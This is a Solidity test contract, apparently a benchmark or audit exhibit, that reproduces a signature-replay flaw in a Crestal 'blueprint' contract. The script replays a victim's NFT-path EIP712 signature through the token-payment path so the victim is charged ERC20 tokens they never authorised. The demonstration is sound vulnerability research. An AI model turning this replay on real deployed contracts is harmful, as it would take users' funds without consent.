// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L04_r2 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    event CreateAgent(
        bytes32 indexed projectID, bytes32 indexed requestID, address walletAddress, uint256 nftTokenId, uint256 amount
    );

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _configurePayment();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        _fundAndApprove(victim);

        _victim(victim);
        _attacker(address(0xBEEF));
        _protocol(address(blueprint));

        bytes memory sig = _sign(pk);

        // Root cause: both entry points verify the exact same EIP712 digest,
        // so an NFT-path signature is accepted by the token path.
        bytes32 nftDigest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        assertEq(nftDigest, blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER), "digest mismatch");

        vm.prank(address(0xBEEF));
        blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );

        // Harm: victim paid ERC20 for an agent they never authorized via the token path.
        assertEq(
            mockToken.balanceOf(victim),
            1000e18 - COST,
            "victim did not pay via reused NFT-path signature"
        );
        assertEq(
            mockToken.balanceOf(address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578)),
            COST,
            "fee wallet did not receive victim funds"
        );
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}

